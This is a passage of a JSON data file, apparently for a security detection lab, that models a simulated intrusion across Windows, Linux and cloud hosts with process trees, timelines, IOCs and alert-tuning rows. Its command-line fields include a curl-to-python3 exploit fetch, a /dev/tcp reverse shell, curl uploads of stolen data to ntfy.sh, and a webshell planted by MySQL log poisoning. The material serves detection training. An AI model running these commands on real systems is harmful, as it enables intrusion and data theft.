     "techniqueId": "T1505.003",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-gallery",
      "ioc-ax-gallery-md5"
     ]
    },
    {
     "id": "awt-3",
     "timestamp": "2026-11-11T02:16:12Z",
     "category": "endpoint",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-cmd3",
     "summary": "BLUEBEAM hex-boundary wrapper",
     "details": "cmd.exe under w3wp ran whoami /priv bracketed by hex echoes and cd.",
     "techniqueId": "T1059.003",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-wrapper"
     ]
    },
    {
     "id": "awt-4",
     "timestamp": "2026-11-11T02:17:40Z",
     "category": "network",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-certutil",
     "summary": "by.exe pulled from staging host",
     "details": "certutil urlcache download from 103.140.154.152:8080 into ProgramData.",
     "techniqueId": "T1105",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-stg",
      "ioc-ax-url-by"
     ]
    },
    {
     "id": "awt-5",
     "timestamp": "2026-11-11T02:18:05Z",
     "category": "endpoint",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-start",
     "summary": "Potato-style escalation to SYSTEM",
     "details": "start.exe \"-t * -p cmd.exe -l 1337\" produced a SYSTEM whoami child.",
     "techniqueId": "T1134.001",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-start"
     ]
    },
    {
     "id": "awt-6",
     "timestamp": "2026-11-11T03:02:51Z",
     "category": "endpoint",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-sqlcmd",
     "summary": "sqlservr → cmd → curl to ntfy artex topic",
     "details": "xp_cmdshell-style execution posting an intent-ID .out file to ntfy.sh.",
     "techniqueId": "T1059.003",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-ntfy",
      "ioc-ax-intent"
     ],
     "trigger": true
    },
    {
     "id": "awt-7",
     "timestamp": "2026-11-11T03:05:30Z",
     "category": "network",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-curl",
     "summary": "Staged CSV posted to webhook.site",
     "details": "ebx_chunk1.csv uploaded with curl -X POST --data-binary.",
     "techniqueId": "T1567.004",
     "severity": "high",
     "iocIds": [
      "ioc-ax-webhook"
     ]
    },
    {
     "id": "awt-8",
     "timestamp": "2026-11-11T03:20:10Z",
     "category": "endpoint",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-nltest",
     "summary": "Domain trust discovery under sqlservr",
     "details": "nltest /domain_trusts from the SQL service lineage.",
     "techniqueId": "T1482",
     "severity": "high",
     "iocIds": []
    },
    {
     "id": "awt-9",
     "timestamp": "2026-11-11T03:24:40Z",
     "category": "authentication",
     "host": "DC-LAB-01",
     "processId": "",
     "summary": "Kerberos 0x6 burst from the SQL host",
     "details": "34 unknown-principal TGT requests in 10 minutes, including esxi and vcenter.",
     "techniqueId": "T1087.002",
     "severity": "high",
     "iocIds": []
    }
   ]
  },
  "artex-lnx": {
   "id": "inv-artex-lnx",
   "title": "BLUEBEAM operator session — Weaver OA (Linux)",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "triggerProcess": "al-sh1",
   "triggerEvent": "alt-5",
   "processes": [
    {
     "id": "al-java",
     "host": "LNX-OA-LAB-02",
     "pid": 1880,
     "ppid": 1,
     "parentId": null,
     "name": "java",
     "path": "/usr/lib/jvm/java-11/bin/java",
     "command": "java -Xmx4g -jar /app/weaver/resin/lib/resin.jar start",
     "user": "weaver",
     "created": "2026-11-01T00:00:30Z",
     "sha256": "b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1b1",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "legitimate"
    },
    {
     "id": "al-mysqld",
     "host": "LNX-OA-LAB-02",
     "pid": 1102,
     "ppid": 1,
     "parentId": null,
     "name": "mysqld",
     "path": "/usr/sbin/mysqld",
     "command": "/usr/sbin/mysqld --general_log=1 --general_log_file=/app/weaver/ecology/i1279_808615.jsp",
     "user": "mysql",
     "created": "2026-11-11T01:58:40Z",
     "sha256": "b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "suspicious"
    },
    {
     "id": "al-sh1",
     "host": "LNX-OA-LAB-02",
     "pid": 4410,
     "ppid": 1880,
     "parentId": "al-java",
     "name": "sh",
     "path": "/bin/sh",
     "command": "/bin/sh -c cd \"/app/weaver/ecology\";id;echo 5522ec0c9b6c;pwd;echo 09d8c8f0",
     "user": "weaver",
     "created": "2026-11-11T02:01:12Z",
     "sha256": "b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "trigger"
    },
    {
     "id": "al-sh2",
     "host": "LNX-OA-LAB-02",
     "pid": 4455,
     "ppid": 1880,
     "parentId": "al-java",
     "name": "sh",
     "path": "/bin/sh",
     "command": "sh -c curl -s http://203.0.113.77/copy_fail_exp.py | python3",
     "user": "weaver",
     "created": "2026-11-11T02:05:30Z",
     "sha256": "b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3b3",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "suspicious"
    },
    {
     "id": "al-py",
     "host": "LNX-OA-LAB-02",
     "pid": 4461,
     "ppid": 4455,
     "parentId": "al-sh2",
     "name": "python3",
     "path": "/usr/bin/python3",
     "command": "python3 -",
     "user": "weaver",
     "created": "2026-11-11T02:05:31Z",
     "sha256": "b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4b4",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "suspicious"
    },
    {
     "id": "al-bash",
     "host": "LNX-OA-LAB-02",
     "pid": 4502,
     "ppid": 1880,
     "parentId": "al-java",
     "name": "bash",
     "path": "/bin/bash",
     "command": "bash -c \"bash -i >& /dev/tcp/154.197.141.246/8889 0>&1\"",
     "user": "weaver",
     "created": "2026-11-11T02:06:02Z",
     "sha256": "b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5b5",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "suspicious"
    },
    {
     "id": "al-curl",
     "host": "LNX-OA-LAB-02",
     "pid": 4520,
     "ppid": 4502,
     "parentId": "al-bash",
     "name": "curl",
     "path": "/usr/bin/curl",
     "command": "curl -s -F file=@/tmp/.cache/ldap_dump.ldif https://ntfy.sh/artex-7c1e",
     "user": "weaver",
     "created": "2026-11-11T02:09:44Z",
     "sha256": "b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6b6",
     "integrity": "n/a",
     "signature": "n/a",
     "classification": "suspicious"
    }
   ],
   "timeline": [
    {
     "id": "alt-1",
     "timestamp": "2026-11-11T01:40:02Z",
     "category": "network",
     "host": "LNX-OA-LAB-02",
     "processId": "al-java",
     "summary": "Weaver checkLogin spray burst",
     "details": "42 POSTs to /api/hrm/login/checkLogin from one source in 10 minutes.",
     "techniqueId": "T1110.003",
     "severity": "medium",
     "iocIds": [
      "ioc-ax-spray"
     ]
    },
    {
     "id": "alt-2",
     "timestamp": "2026-11-11T01:52:19Z",
     "category": "network",
     "host": "LNX-OA-LAB-02",
     "processId": "al-java",
     "summary": "checkVsql SQLi probe",
     "details": "Authenticated probe of /api/cube/form/checkVsql.",
     "techniqueId": "T1190",
     "severity": "high",
     "iocIds": [
      "ioc-ax-vsql"
     ]
    },
    {
     "id": "alt-3",
     "timestamp": "2026-11-11T01:58:44Z",
     "category": "file",
     "host": "LNX-OA-LAB-02",
     "processId": "al-mysqld",
     "summary": "mysqld wrote a JSP (log poisoning)",
     "details": "general_log_file pointed into the web root; the log now contains a scriptlet.",
     "techniqueId": "T1505.003",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-jsp"
     ]
    },
    {
     "id": "alt-4",
     "timestamp": "2026-11-11T02:01:10Z",
     "category": "network",
     "host": "LNX-OA-LAB-02",
     "processId": "al-java",
     "summary": "JSP webshell t/m request from staging IP",
     "details": "GET i1279_808615.jsp?t=…&m=sql from 103.140.154.152.",
     "techniqueId": "T1505.003",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-jsp",
      "ioc-ax-stg"
     ]
    },
    {
     "id": "alt-5",
     "timestamp": "2026-11-11T02:01:12Z",
     "category": "endpoint",
     "host": "LNX-OA-LAB-02",
     "processId": "al-sh1",
     "summary": "BLUEBEAM wrapper (Linux)",
     "details": "id bracketed by echo <hex>;pwd;echo <hex> under the Java app server.",
     "techniqueId": "T1059.004",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-wrapper"
     ],
     "trigger": true
    },
    {
     "id": "alt-6",
     "timestamp": "2026-11-11T02:05:30Z",
     "category": "endpoint",
     "host": "LNX-OA-LAB-02",
     "processId": "al-sh2",
     "summary": "copy_fail PoC piped into python3",
     "details": "CVE-2026-31431 PoC fetched with curl and executed filelessly.",
     "techniqueId": "T1068",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-copyfail"
     ]
    },
    {
     "id": "alt-7",
     "timestamp": "2026-11-11T02:06:02Z",
     "category": "network",
     "host": "LNX-OA-LAB-02",
     "processId": "al-bash",
     "summary": "Reverse shell to 154.197.141.246:8889",
     "details": "/dev/tcp reverse shell to the reported target.",
     "techniqueId": "T1059.004",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-rev"
     ]
    },
    {
     "id": "alt-8",
     "timestamp": "2026-11-11T02:09:44Z",
     "category": "network",
     "host": "LNX-OA-LAB-02",
     "processId": "al-curl",
     "summary": "LDAP dump pushed to ntfy artex topic",
     "details": "curl -F upload of ldap_dump.ldif.",
     "techniqueId": "T1567.004",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-ntfy"
     ]
    }
   ]
  },
  "artex-cloud": {
   "id": "inv-artex-cloud",
   "title": "ARTEX agent in App Service and cloud control plane",
   "hosts": [
    "APPSVC-LAB-0000"
   ],
   "triggerProcess": "ac-ps",
   "triggerEvent": "act-2",
   "processes": [
    {
     "id": "ac-kudu",
     "host": "APPSVC-LAB-0000",
     "pid": 900,
     "ppid": 1,
     "parentId": null,
     "name": "Kudu.Services.Web",
     "path": "D:\\Program Files (x86)\\SiteExtensions\\Kudu\\Kudu.Services.Web.dll",
     "command": "w3wp.exe (Kudu SCM site)",
     "user": "lab-app-0000",
     "created": "2026-11-11T22:09:58Z",
     "sha256": "c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1c1",
     "integrity": "n/a",
     "signature": "Signed: Microsoft",
     "classification": "legitimate"
    },
    {
     "id": "ac-ps",
     "host": "APPSVC-LAB-0000",
     "pid": 1220,
     "ppid": 900,
     "parentId": "ac-kudu",
     "name": "powershell.exe",
     "path": "D:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "command": "powershell.exe -ep bypass -File D:\\home\\site\\wwwroot\\i3301_381c02c9.ps1 -QF c:\\site\\wwwroot\\q_tabs.sql -OF D:\\home\\site\\wwwroot\\i3301_381c02c9.out",
     "user": "lab-app-0000",
     "created": "2026-11-11T22:10:20Z",
     "sha256": "c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2c2",
     "integrity": "n/a",
     "signature": "Signed: Microsoft",
     "classification": "trigger"
    }
   ],
   "timeline": [
    {
     "id": "act-1",
     "timestamp": "2026-11-11T22:10:00Z",
     "category": "network",
     "host": "APPSVC-LAB-0000",
     "processId": "ac-kudu",
     "summary": "VFS PUT of .ps1/.sql via python-requests",
     "details": "Scripted Kudu VFS upload into wwwroot from a staging address.",
     "techniqueId": "T1105",
     "severity": "high",
     "iocIds": [
      "ioc-ax-kudu",
      "ioc-ax-ps1"
     ]
    },
    {
     "id": "act-2",
     "timestamp": "2026-11-11T22:10:20Z",
     "category": "endpoint",
     "host": "APPSVC-LAB-0000",
     "processId": "ac-ps",
     "summary": "/api/command runs intent-ID script",
     "details": "PowerShell executes i3301_381c02c9.ps1 -QF q_tabs.sql -OF *.out.",
     "techniqueId": "T1059.001",
     "severity": "critical",
     "iocIds": [
      "ioc-ax-ps1",
      "ioc-ax-qtabs"
     ],
     "trigger": true
    },
    {
     "id": "act-3",
     "timestamp": "2026-11-11T22:31:45Z",
     "category": "cloud",
     "host": "azure:lab-subscription",
     "processId": "",
     "summary": "Storage ListKeys from first-seen IP",
     "details": "App identity lab-sp-app listed keys for stlabdata01.",
     "techniqueId": "T1552",
     "severity": "medium",
     "iocIds": [
      "ioc-ax-lk"
     ]
    },
    {
     "id": "act-4",
     "timestamp": "2026-11-11T22:40:12Z",
     "category": "cloud",
     "host": "sql-lab-01.database.windows.net",
     "processId": "",
     "summary": "Scoped credential dropped",
     "details": "DROP DATABASE SCOPED CREDENTIAL via a Python client.",
     "techniqueId": "T1213",
     "severity": "high",
     "iocIds": [
      "ioc-ax-lk"
     ]
    },
    {
     "id": "act-5",
     "timestamp": "2026-11-11T23:05:33Z",
     "category": "cloud",
     "host": "aws:000000000000",
     "processId": "",
     "summary": "CodeDeploy recon_probe_ archive",
     "details": "CreateDeployment referencing recon_probe_3fa9c2d1.zip via Boto3.",
     "techniqueId": "T1651",
     "severity": "high",
     "iocIds": [
      "ioc-ax-cd"
     ]
    },
    {
     "id": "act-6",
     "timestamp": "2026-11-11T23:07:02Z",
     "category": "cloud",
     "host": "aws:000000000000",
     "processId": "",
     "summary": "EC2 DryRun with reported AMI",
     "details": "RunInstances ami-0661cce2d6259c605 returned Client.DryRunOperation.",
     "techniqueId": "T1578.002",
     "severity": "high",
     "iocIds": [
      "ioc-ax-ami",
      "ioc-ax-cd"
     ]
    }
   ]
  }
 },
 "invMap": {
  "artex-exposure": "artex-lnx",
  "artex-webshell-proc": "artex-win",
  "artex-markers": "artex-cloud",
  "artex-exfil": "artex-win",
  "artex-ioc": "artex-win",
  "artex-webshell-drop": "artex-lnx",
  "artex-wrapper": "artex-lnx",
  "artex-privesc": "artex-win",
  "artex-edge": "artex-lnx",
  "artex-cloud": "artex-cloud",
  "artex-ad": "artex-win"
 },
 "iocs": [
  {
   "id": "ioc-ax-stg",
   "investigation": "inv-artex-win",
   "type": "IPv4",
   "value": "103.140.154.152",
   "first": "2026-11-11T02:01:10Z",
   "last": "2026-11-11T02:17:40Z",
   "score": 95,
   "classification": "malicious",
   "confidence": "high",
   "category": "staging / C2",
   "context": "High-confidence tier in the published set; payloads served from :8080.",
   "hosts": [
    "WIN-IIS-LAB-01",
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "ARTEX / BLUEBEAM IOC Sweep",
    "Edge / WAF"
   ],
   "events": [
    "awt-1",
    "awt-4",
    "alt-4"
   ],
   "related": [
    "ioc-ax-url-by",
    "ioc-ax-jsp"
   ]
  },
  {
   "id": "ioc-ax-url-by",
   "investigation": "inv-artex-win",
   "type": "URL",
   "value": "http://103.140.154.152:8080/by.exe",
   "first": "2026-11-11T02:17:40Z",
   "last": "2026-11-11T02:17:40Z",
   "score": 94,
   "classification": "malicious",
   "confidence": "high",
   "category": "payload delivery",
   "context": "Published staging URL; Potato-family binary.",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "ARTEX / BLUEBEAM IOC Sweep"
   ],
   "events": [
    "awt-4"
   ],
   "related": [
    "ioc-ax-stg",
    "ioc-ax-start"
   ]
  },
  {
   "id": "ioc-ax-gallery",
   "investigation": "inv-artex-win",
   "type": "File path",
   "value": "C:\\inetpub\\wwwroot\\media\\gallery\\gallery_261_Pic.aspx",
   "first": "2026-11-11T02:14:30Z",
   "last": "2026-11-11T02:14:30Z",
   "score": 88,
   "classification": "malicious",
   "confidence": "high",
   "category": "webshell",
   "context": "Reported webshell name inside a masquerading media path.",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "Webshell Drop"
   ],
   "events": [
    "awt-2"
   ],
   "related": [
    "ioc-ax-gallery-md5"
   ]
  },
  {
   "id": "ioc-ax-gallery-md5",
   "investigation": "inv-artex-win",
   "type": "MD5",
   "value": "3f159d0ac03bc46eaab64019b80c8ada",
   "first": "2026-11-11T02:14:30Z",
   "last": "2026-11-11T02:14:30Z",
   "score": 96,
   "classification": "malicious",
   "confidence": "high",
   "category": "webshell",
   "context": "Published MD5 for gallery_261_Pic.aspx.",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "ARTEX / BLUEBEAM Exact Hashes"
   ],
   "events": [
    "awt-2"
   ],
   "related": [
    "ioc-ax-gallery"
   ]
  },
  {
   "id": "ioc-ax-start",
   "investigation": "inv-artex-win",
   "type": "File path",
   "value": "C:\\ProgramData\\start.exe",
   "first": "2026-11-11T02:18:05Z",
   "last": "2026-11-11T02:18:05Z",
   "score": 88,
   "classification": "malicious",
   "confidence": "high",
   "category": "privilege escalation",
   "context": "JayPotato-style launcher staged in ProgramData.",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "Potato Family & CVE-2026-31431 PoC Escalation"
   ],
   "events": [
    "awt-5"
   ],
   "related": [
    "ioc-ax-url-by"
   ]
  },
  {
   "id": "ioc-ax-wrapper",
   "investigation": "inv-artex-win",
   "type": "Command marker",
   "value": "echo <hex> & cd & echo <hex>  |  echo <hex>;pwd;echo <hex>",
   "first": "2026-11-11T02:01:12Z",
   "last": "2026-11-11T02:16:12Z",
   "score": 90,
   "classification": "malicious",
   "confidence": "high",
   "category": "webshell client",
   "context": "BLUEBEAM client output-boundary wrapper on both platforms.",
   "hosts": [
    "WIN-IIS-LAB-01",
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "BLUEBEAM Hex-Boundary Command Wrapper"
   ],
   "events": [
    "awt-3",
    "alt-5"
   ],
   "related": [
    "ioc-ax-stg"
   ]
  },
  {
   "id": "ioc-ax-ntfy",
   "investigation": "inv-artex-win",
   "type": "URL",
   "value": "https://ntfy.sh/artex-7c1e",
   "first": "2026-11-11T02:09:44Z",
   "last": "2026-11-11T03:02:51Z",
   "score": 93,
   "classification": "malicious",
   "confidence": "high",
   "category": "exfiltration",
   "context": "Synthetic topic following the reported ntfy.sh/artex-* naming.",
   "hosts": [
    "WIN-IIS-LAB-01",
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "ARTEX Literal Markers",
    "Scripted Upload to webhook.site / ntfy.sh"
   ],
   "events": [
    "awt-6",
    "alt-8"
   ],
   "related": [
    "ioc-ax-intent"
   ]
  },
  {
   "id": "ioc-ax-intent",
   "investigation": "inv-artex-win",
   "type": "File name",
   "value": "i4471_3fa9c2.out",
   "first": "2026-11-11T03:02:51Z",
   "last": "2026-11-11T03:02:51Z",
   "score": 80,
   "classification": "suspicious",
   "confidence": "medium",
   "category": "staging",
   "context": "Intent-ID output file naming (i<id>_<hex>.out).",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "ARTEX Literal Markers & Intent-ID Files"
   ],
   "events": [
    "awt-6"
   ],
   "related": [
    "ioc-ax-ntfy"
   ]
  },
  {
   "id": "ioc-ax-webhook",
   "investigation": "inv-artex-win",
   "type": "Domain",
   "value": "webhook.site",
   "first": "2026-11-11T03:05:30Z",
   "last": "2026-11-11T03:05:30Z",
   "score": 40,
   "classification": "contextual",
   "confidence": "high",
   "category": "legitimate service",
   "context": "Legitimate service; suspicious only with server lineage and an upload.",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "rules": [
    "Scripted Upload to webhook.site / ntfy.sh"
   ],
   "events": [
    "awt-7"
   ],
   "related": [
    "ioc-ax-ntfy"
   ]
  },
  {
   "id": "ioc-ax-spray",
   "investigation": "inv-artex-lnx",
   "type": "IPv4",
   "value": "45.87.53.6",
   "first": "2026-11-11T01:40:02Z",
   "last": "2026-11-11T01:40:02Z",
   "score": 70,
   "classification": "suspicious",
   "confidence": "medium",
   "category": "credential access",
   "context": "Artex-Medium tier in the published set.",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "Weaver OA checkLogin Spray"
   ],
   "events": [
    "alt-1"
   ],
   "related": []
  },
  {
   "id": "ioc-ax-vsql",
   "investigation": "inv-artex-lnx",
   "type": "IPv4",
   "value": "45.152.64.65",
   "first": "2026-11-11T01:52:19Z",
   "last": "2026-11-11T01:52:19Z",
   "score": 70,
   "classification": "suspicious",
   "confidence": "medium",
   "category": "initial access",
   "context": "Artex-Medium tier in the published set.",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "ARTEX & Weaver OA Webshell / Probe Requests"
   ],
   "events": [
    "alt-2"
   ],
   "related": [
    "ioc-ax-jsp"
   ]
  },
  {
   "id": "ioc-ax-jsp",
   "investigation": "inv-artex-lnx",
   "type": "File path",
   "value": "/app/weaver/ecology/i1279_808615.jsp",
   "first": "2026-11-11T01:58:44Z",
   "last": "2026-11-11T02:01:10Z",
   "score": 95,
   "classification": "malicious",
   "confidence": "high",
   "category": "webshell",
   "context": "Reported path; written by mysqld via general-log poisoning.",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "Webshell Drop",
    "Edge / WAF"
   ],
   "events": [
    "alt-3",
    "alt-4"
   ],
   "related": [
    "ioc-ax-stg"
   ]
  },
  {
   "id": "ioc-ax-copyfail",
   "investigation": "inv-artex-lnx",
   "type": "File name",
   "value": "copy_fail_exp.py",
   "first": "2026-11-11T02:05:30Z",
   "last": "2026-11-11T02:05:30Z",
   "score": 90,
   "classification": "malicious",
   "confidence": "high",
   "category": "privilege escalation",
   "context": "Public PoC name for CVE-2026-31431; fetched from a documentation-range address in this lab.",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "Potato Family & CVE-2026-31431 PoC Escalation"
   ],
   "events": [
    "alt-6"
   ],
   "related": []
  },
  {
   "id": "ioc-ax-rev",
   "investigation": "inv-artex-lnx",
   "type": "IPv4",
   "value": "154.197.141.246",
   "first": "2026-11-11T02:06:02Z",
   "last": "2026-11-11T02:06:02Z",
   "score": 96,
   "classification": "malicious",
   "confidence": "high",
   "category": "command and control",
   "context": "Reported reverse-shell target (:8889).",
   "hosts": [
    "LNX-OA-LAB-02"
   ],
   "rules": [
    "ARTEX / BLUEBEAM IOC Sweep"
   ],
   "events": [
    "alt-7"
   ],
   "related": [
    "ioc-ax-stg"
   ]
  },
  {
   "id": "ioc-ax-kudu",
   "investigation": "inv-artex-cloud",
   "type": "IPv4",
   "value": "116.206.125.116",
   "first": "2026-11-11T22:10:00Z",
   "last": "2026-11-11T22:10:00Z",
   "score": 92,
   "classification": "malicious",
   "confidence": "high",
   "category": "staging / C2",
   "context": "High-confidence tier; drove scripted Kudu API use here.",
   "hosts": [
    "APPSVC-LAB-0000"
   ],
   "rules": [
    "Scripted Kudu Command / VFS API Use"
   ],
   "events": [
    "act-1"
   ],
   "related": [
    "ioc-ax-ps1"
   ]
  },
  {
   "id": "ioc-ax-ps1",
   "investigation": "inv-artex-cloud",
   "type": "File path",
   "value": "D:\\home\\site\\wwwroot\\i3301_381c02c9.ps1",
   "first": "2026-11-11T22:10:00Z",
   "last": "2026-11-11T22:10:20Z",
   "score": 93,
   "classification": "malicious",
   "confidence": "high",
   "category": "execution",
   "context": "Reported intent-ID script path.",
   "hosts": [
    "APPSVC-LAB-0000"
   ],
   "rules": [
    "ARTEX Literal Markers & Intent-ID Files"
   ],
   "events": [
    "act-1",
    "act-2"
   ],
   "related": [
    "ioc-ax-qtabs"
   ]
  },
  {
   "id": "ioc-ax-qtabs",
   "investigation": "inv-artex-cloud",
   "type": "File path",
   "value": "c:\\site\\wwwroot\\q_tabs.sql",
   "first": "2026-11-11T22:10:20Z",
   "last": "2026-11-11T22:10:20Z",
   "score": 90,
   "classification": "malicious",
   "confidence": "high",
   "category": "collection",
   "context": "Reported SQL module input file.",
   "hosts": [
    "APPSVC-LAB-0000"
   ],
   "rules": [
    "ARTEX Literal Markers & Intent-ID Files"
   ],
   "events": [
    "act-2"
   ],
   "related": [
    "ioc-ax-ps1"
   ]
  },
  {
   "id": "ioc-ax-lk",
   "investigation": "inv-artex-cloud",
   "type": "IPv4",
   "value": "188.253.121.53",
   "first": "2026-11-11T22:31:45Z",
   "last": "2026-11-11T22:40:12Z",
   "score": 88,
   "classification": "malicious",
   "confidence": "high",
   "category": "cloud access",
   "context": "High-confidence tier; first-seen IP for the app identity.",
   "hosts": [
    "azure:lab-subscription"
   ],
   "rules": [
    "Cloud Control-Plane Probing"
   ],
   "events": [
    "act-3",
    "act-4"
   ],
   "related": []
  },
  {
   "id": "ioc-ax-cd",
   "investigation": "inv-artex-cloud",
   "type": "IPv4",
   "value": "139.84.132.91",
   "first": "2026-11-11T23:05:33Z",
   "last": "2026-11-11T23:07:02Z",
   "score": 90,
   "classification": "malicious",
   "confidence": "high",
   "category": "cloud execution",
   "context": "High-confidence tier; Boto3 CodeDeploy and EC2 calls.",
   "hosts": [
    "aws:000000000000"
   ],
   "rules": [
    "Cloud Control-Plane Probing"
   ],
   "events": [
    "act-5",
    "act-6"
   ],
   "related": [
    "ioc-ax-ami"
   ]
  },
  {
   "id": "ioc-ax-ami",
   "investigation": "inv-artex-cloud",
   "type": "AWS AMI",
   "value": "ami-0661cce2d6259c605",
   "first": "2026-11-11T23:07:02Z",
   "last": "2026-11-11T23:07:02Z",
   "score": 62,
   "classification": "suspicious",
   "confidence": "medium",
   "category": "cloud infrastructure",
   "context": "Reported AMI; may also be a public image used legitimately.",
   "hosts": [
    "aws:000000000000"
   ],
   "rules": [
    "CodeDeploy Probe Archive / Reported AMI"
   ],
   "events": [
    "act-6"
   ],
   "related": [
    "ioc-ax-cd"
   ]
  }
 ],
 "tuning": {
  "artex-exfil": {
   "mode": "flags",
   "note": "Original = Sigma 03 logic (tool + destination + upload switch). Tuned controls: exclude known-good, require server-process parent, excluded hosts/users.",
   "rows": [
    {
     "id": "ex-1",
     "malicious": true,
     "host": "WIN-IIS-LAB-01",
     "user": "NT SERVICE\\MSSQLSERVER",
     "process": "curl.exe",
     "parent": "cmd.exe (sqlservr lineage)",
     "timestamp": "2026-11-11T03:05:30Z",
     "upload": true,
     "unusualParent": true,
     "knownGood": false
    },
    {
     "id": "ex-2",
     "malicious": true,
     "host": "LNX-OA-LAB-02",
     "user": "weaver",
     "process": "curl",
     "parent": "bash (java lineage)",
     "timestamp": "2026-11-11T02:09:44Z",
     "upload": true,
     "unusualParent": true,
     "knownGood": false
    },
    {
     "id": "ex-3",
     "malicious": true,
     "host": "WIN-IIS-LAB-01",
     "user": "NT SERVICE\\MSSQLSERVER",
     "process": "curl.exe",
     "parent": "cmd.exe (sqlservr lineage)",
     "timestamp": "2026-11-11T03:02:51Z",
     "upload": false,
     "unusualParent": true,
     "knownGood": false
    },
    {
     "id": "ex-4",
     "malicious": false,
     "host": "CI-RUNNER-01",
     "user": "svc-ci",
     "process": "curl",
     "parent": "bash",
     "timestamp": "2026-11-11T09:00:00Z",
     "upload": true,
     "unusualParent": false,
     "knownGood": true
    },
    {
     "id": "ex-5",
     "malicious": false,
     "host": "DEV-WS-014",
     "user": "LAB\\dev14",
     "process": "pwsh.exe",
     "parent": "WindowsTerminal.exe",
     "timestamp": "2026-11-11T10:12:00Z",
     "upload": true,
     "unusualParent": false,
     "knownGood": false
    },
    {
     "id": "ex-6",
     "malicious": false,
     "host": "MON-LAB-01",
     "user": "svc-monitor",
     "process": "python3",
     "parent": "systemd",
     "timestamp": "2026-11-11T10:30:00Z",
     "upload": true,
     "unusualParent": false,
     "knownGood": true
    },
    {
     "id": "ex-7",
     "malicious": false,
     "host": "DEV-WS-015",
     "user": "LAB\\dev15",
     "process": "curl",
     "parent": "bash",
     "timestamp": "2026-11-11T11:00:00Z",
     "upload": false,
     "unusualParent": false,
     "knownGood": false
    },
    {
     "id": "ex-8",
     "malicious": true,
     "host": "WIN-IIS-LAB-01",
     "user": "IIS APPPOOL\\DefaultAppPool",
     "process": "powershell.exe",
     "parent": "w3wp.exe",
     "timestamp": "2026-11-11T03:07:02Z",
     "upload": true,
     "unusualParent": true,
     "knownGood": false
    }
   ]
  },
  "artex-ad": {
   "mode": "count",
   "note": "Original = 0x6 count >= 20 per source per window (kql/10, sigma/10). Tuned threshold comes from the control; exclude known-good removes the labelled scanner.",
   "rows": [
    {
     "id": "k-1",
     "malicious": true,
     "host": "10.20.30.15 (WIN-IIS-LAB-01)",
     "user": "NT SERVICE\\MSSQLSERVER",
     "process": "lsass.exe",
     "parent": "-",
     "timestamp": "2026-11-11T03:24:40Z",
     "count": 34,
     "knownGood": false
    },
    {
     "id": "k-2",
     "malicious": true,
     "host": "10.20.30.22 (LNX-OA-LAB-02)",
     "user": "weaver",
     "process": "python3",
     "parent": "bash",
     "timestamp": "2026-11-11T02:12:00Z",
     "count": 12,
     "knownGood": false
    },
    {
     "id": "k-3",
     "malicious": false,
     "host": "10.20.40.9 (SCAN-LAB-01)",
     "user": "svc-vulnscan",
     "process": "scanner",
     "parent": "services.exe",
     "timestamp": "2026-11-11T05:00:00Z",
     "count": 45,
     "knownGood": true
    },
    {
     "id": "k-4",
     "malicious": false,
     "host": "10.20.50.7 (APP-LAB-07)",
     "user": "svc-app07",
     "process": "app.exe",
     "parent": "services.exe",
     "timestamp": "2026-11-11T06:00:00Z",
     "count": 6,
     "knownGood": false
    },
    {
     "id": "k-5",
     "malicious": false,
     "host": "10.20.60.31 (WS-LAB-031)",
     "user": "LAB\\user31",
     "process": "lsass.exe",
